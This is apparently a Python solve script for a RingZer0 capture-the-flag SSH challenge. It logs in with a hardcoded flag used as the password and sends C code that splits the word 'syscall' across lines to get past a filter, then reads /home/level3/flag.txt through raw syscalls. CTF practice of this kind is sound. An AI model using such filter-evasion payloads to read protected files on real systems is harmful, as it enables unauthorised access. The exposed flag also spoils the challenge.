#!/usr/bin/env python3
import re
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10230
USER = "level3"
PASSWORD = "FLAG-0416ewrN2o058901Aqf4w9hsyH0dfqzd"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def recv_all(chan, wait=0.7):
    end = time.time() + wait
    data = b""
    while time.time() < end:
        if chan.recv_ready():
            data += chan.recv(8192)
            end = time.time() + wait
        else:
            time.sleep(0.05)
    return data.decode("utf-8", "replace")


def run(payload):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
    )
    chan = client.invoke_shell(width=160, height=60)
    text = recv_all(chan, 1.0)
    for line in payload.splitlines():
        chan.send(line + "\n")
        text += recv_all(chan, 0.05)
    chan.send("DONE\n")
    text += recv_all(chan, 2.5)
    client.close()
    return text


def main():
    payload = """long sy\\
scall(long n, ...);
char p[]="/home/level3/flag.txt";
long fd=sy\\
scall(2,p,0);
char b[256];
long n=sy\\
scall(0,fd,b,sizeof(b)-1);
if(n>0){b[n]=0; sy\\
scall(1,1,b,n);}
"""
    print("PAYLOAD_START")
    print(payload)
    print("PAYLOAD_END")
    out = run(payload)
    print(out)
    flags = FLAG_RE.findall(out)
    if flags:
        print(f"LEVEL3_FLAG={flags[-1]}")
        return 0
    print("NO_FLAG")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
